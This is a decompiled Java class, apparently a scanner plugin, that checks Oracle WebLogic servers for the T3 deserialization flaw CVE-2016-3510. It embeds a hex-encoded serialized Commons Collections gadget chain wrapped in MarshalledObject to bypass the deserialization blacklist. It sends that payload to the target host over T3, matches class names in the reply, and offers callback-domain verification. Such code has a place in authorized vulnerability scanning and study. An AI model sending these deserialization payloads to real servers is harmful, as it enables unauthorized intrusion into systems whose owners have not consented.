/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2016_3510 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2016-3510)";
    private String descript = "MarshalledObject \u7c7b\u7ed5\u8fc7\u9ed1\u540d\u5355\u3002";
    private String code = "CVE-2016-3510";

    public String Check(String string) throws Exception {
        String string2 = "aced0005737200257765626c6f6769632e636f7262612e7574696c732e4d61727368616c6c65644f626a656374592161d5f3d1dbb6020002490004686173685b00086f626a42797465737400025b427870b6f794cf757200025b42acf317f8060854e0020000787000000130aced00057372003a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e496e766f6b65725472616e73666f726d657287e8ff6b7b7cce380200035b000569417267737400135b4c6a6176612f6c616e672f4f626a6563743b4c000b694d6574686f644e616d657400124c6a6176612f6c616e672f537472696e673b5b000b69506172616d54797065737400125b4c6a6176612f6c616e672f436c6173733b7870757200135b4c6a6176612e6c616e672e4f626a6563743b90ce589f1073296c02000078700000000074000a67657452756e74696d65757200125b4c6a6176612e6c616e672e436c6173733bab16d7aecbcd5a99020000787000000001767200106a6176612e6c616e672e53797374656d00000000000000000000007870";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.2.0", "12.1.3.0", "12.2.1.0"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2016_3510 cVE_2016_3510 = new CVE_2016_3510();
        String string = cVE_2016_3510.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
